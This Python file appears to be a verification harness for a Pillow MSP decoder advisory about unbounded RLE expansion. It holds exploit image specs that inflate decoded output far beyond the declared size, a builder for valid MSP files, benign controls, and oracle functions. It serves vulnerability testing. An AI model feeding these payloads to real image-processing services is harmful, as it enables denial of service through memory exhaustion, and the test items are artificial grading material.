"""GHSA-gg2r-wvfm-q9rx: unbounded RLE expansion in PIL.MspImagePlugin.MspDecoder.

The vulnerable decoder writes every run into an unbounded buffer, whatever the
declared width, so a few bytes of RLE expand to far more data than the image
holds. The fix caps each row at state.xsize bytes, so the fixed decoder never
produces more than ysize * xsize bytes.

The oracle judges the effect: it records the length of the buffer the decoder
hands to set_as_raw. More than height * width bytes means the expansion was
not bounded by the declared size.
"""

import io
import struct

PAYLOAD_DESCRIPTION = (
    'an object {"width": int, "height": int, "rows": [row, ...]} describing a '
    'run-length encoded Windows Paint v2 ("LinS") MSP image. Each row is null '
    '(zero-length row, i.e. blank white line) or {"runs": [run, ...], "repeat": k '
    '(optional, default 1; the run list is repeated k times within the row)}. A run is '
    '{"fill": byte, "count": 0..255} (an RLE run, encoded 00 count byte) or '
    '{"literal": "<hex>", "times": k (optional, default 1)} (the hex bytes repeated k '
    'times, 1..255 bytes total, encoded len + bytes). Missing rows are zero-length. '
    "The oracle builds the file with a valid header checksum, opens it with "
    "PIL.Image.open and calls load(), which runs MspDecoder.decode."
)

EXPLOITS = [
    {"width": 8, "height": 1,
     "rows": [{"runs": [{"fill": 0, "count": 255}], "repeat": 100}]},
    {"width": 1, "height": 2,
     "rows": [{"runs": [{"literal": "ff", "times": 200}], "repeat": 50},
              {"runs": [{"literal": "00", "times": 200}], "repeat": 50}]},
    {"width": 16, "height": 2,
     "rows": [{"runs": [{"literal": "ffff"}]},
              {"runs": [{"fill": 85, "count": 255}], "repeat": 80}]},
]

BENIGN = [
    {"width": 8, "height": 2,
     "rows": [{"runs": [{"fill": 0, "count": 1}]},
              {"runs": [{"literal": "aa"}]}]},
    {"width": 16, "height": 2,
     "rows": [{"runs": [{"fill": 255, "count": 2}]},
              {"runs": [{"literal": "0ff0"}]}]},
    {"width": 13, "height": 2,
     "rows": [{"runs": [{"literal": "f0f8"}]},
              {"runs": [{"fill": 0, "count": 2}]}]},
    {"width": 64, "height": 4,
     "rows": [{"runs": [{"fill": 255, "count": 4}, {"literal": "00112233"}]},
              {"runs": [{"literal": "01"}], "repeat": 8},
              {"runs": [{"fill": 85, "count": 8}]},
              {"runs": [{"fill": 0, "count": 0}, {"fill": 204, "count": 8}]}]},
    {"width": 1, "height": 1, "rows": [{"runs": [{"literal": "80"}]}]},
    {"width": 32, "height": 2,
     "rows": [{"runs": [{"fill": 15, "count": 1}], "repeat": 4},
              {"runs": [{"literal": "de"}, {"literal": "ad"}, {"fill": 190, "count": 1},
                        {"literal": "ef"}]}]},
    {"width": 100, "height": 3,
     "rows": [{"runs": [{"fill": 0, "count": 13}]},
              {"runs": [{"literal": "00112233445566778899aabbcc"}]},
              {"runs": [{"fill": 255, "count": 6}, {"fill": 0, "count": 7}]}]},
    {"width": 24, "height": 3,
     "rows": [{"runs": [{"literal": "123456"}]},
              {"runs": [{"fill": 1, "count": 3}]},
              {"runs": [{"literal": "abcdef"}]}]},
    {"width": 800, "height": 2,
     "rows": [{"runs": [{"fill": 0, "count": 100}]},
              {"runs": [{"fill": 255, "count": 50},
                        {"literal": "aa", "times": 50}]}]},
    {"width": 9, "height": 1,
     "rows": [{"runs": [{"fill": 7, "count": 0}, {"literal": "ff80"}]}]},
    {"width": 40, "height": 2,
     "rows": [{"runs": [{"literal": "0102"}, {"fill": 3, "count": 3}]},
              {"runs": [{"fill": 255, "count": 5}]}]},
]


def _rows(payload):
    if not isinstance(payload, dict):
        raise ValueError("payload must be an object")
    width = int(payload.get("width", 0))
    height = int(payload.get("height", 0))
    if not (1 <= width <= 4096 and 1 <= height <= 4096):
        raise ValueError("width/height out of range")
    rows = payload.get("rows") or []
    if not isinstance(rows, list):
        raise ValueError("rows must be a list")
    out = []
    for i in range(height):
        spec = rows[i] if i < len(rows) else None
        if not spec:
            out.append((b"", 0))
            continue
        if not isinstance(spec, dict):
            raise ValueError("row must be an object")
        runs = spec.get("runs") or []
        repeat = int(spec.get("repeat", 1))
        if repeat < 0 or repeat > 70000:
            raise ValueError("bad repeat")
        enc = bytearray()
        produced = 0
        for run in runs:
            if not isinstance(run, dict):
                raise ValueError("run must be an object")
            if "fill" in run:
                count = int(run.get("count", 0))
                val = int(run["fill"])
                if not (0 <= count <= 255 and 0 <= val <= 255):
                    raise ValueError("bad fill run")
                enc += bytes((0, count, val))
                produced += count
            elif "literal" in run:
                times = int(run.get("times", 1))
                if not (1 <= times <= 255):
                    raise ValueError("bad times")
                data = bytes.fromhex(str(run["literal"])) * times
                if not (1 <= len(data) <= 255):
                    raise ValueError("bad literal run")
                enc += bytes((len(data),)) + data
                produced += len(data)
            else:
                raise ValueError("unknown run")
        enc = bytes(enc) * repeat
        if len(enc) > 0xFFFF:
            raise ValueError("row too long")
        out.append((enc, produced * repeat))
    return width, height, out


def _build(payload):
    width, height, rows = _rows(payload)
    words = [0] * 16
    words[0] = struct.unpack("<H", b"Li")[0]
    words[1] = struct.unpack("<H", b"nS")[0]
    words[2], words[3] = width, height
    words[4] = words[5] = words[6] = words[7] = 1
    words[8], words[9] = width, height
    chk = 0
    for w in words:
        chk ^= w
    words[12] = chk
    header = struct.pack("<16H", *words)
    rowmap = struct.pack("<%dH" % height, *[len(r[0]) for r in rows])
    body = b"".join(r[0] for r in rows)
    return width, height, header + rowmap + body


def setup(workdir):
    import PIL.Image  # noqa: F401
    from PIL import MspImagePlugin  # noqa: F401
    return {"workdir": workdir}


def invoke(func, ctx, payload):
    from PIL import Image, ImageFile, MspImagePlugin

    width, height, blob = _build(payload)
    bound = height * width

    record = {"decoded": None}
    orig_set_as_raw = ImageFile.PyDecoder.set_as_raw

    def spy(self, data, *a, **kw):
        try:
            n = len(data)
            record["decoded"] = n if record["decoded"] is None else record["decoded"] + n
        except TypeError:
            pass
        return orig_set_as_raw(self, data, *a, **kw)

    cls = MspImagePlugin.MspDecoder
    had_own = "decode" in cls.__dict__
    orig_decode = cls.__dict__.get("decode")
    try:
        ImageFile.PyDecoder.set_as_raw = spy
        if orig_decode is not func:
            cls.decode = func
        im = Image.open(io.BytesIO(blob))
        im.load()
        pixels = im.tobytes()
        size = list(im.size)
        mode = im.mode
    finally:
        ImageFile.PyDecoder.set_as_raw = orig_set_as_raw
        if had_own:
            cls.decode = orig_decode
        elif "decode" in cls.__dict__:
            del cls.decode

    decoded = record["decoded"]
    return {
        "size": size,
        "mode": mode,
        "pixels": pixels.hex(),
        "decoded": -1 if decoded is None else decoded,
        "bound": bound,
    }


def exploited(ctx, payload, result):
    if not isinstance(result, dict):
        return False
    decoded = result.get("decoded", -1)
    bound = result.get("bound", 0)
    return isinstance(decoded, int) and isinstance(bound, int) and decoded > bound


def hostile(ctx, payload):
    try:
        width, _, rows = _rows(payload)
    except Exception:
        return False
    stride = (width + 7) // 8
    return any(produced > max(stride, width) for _, produced in rows)
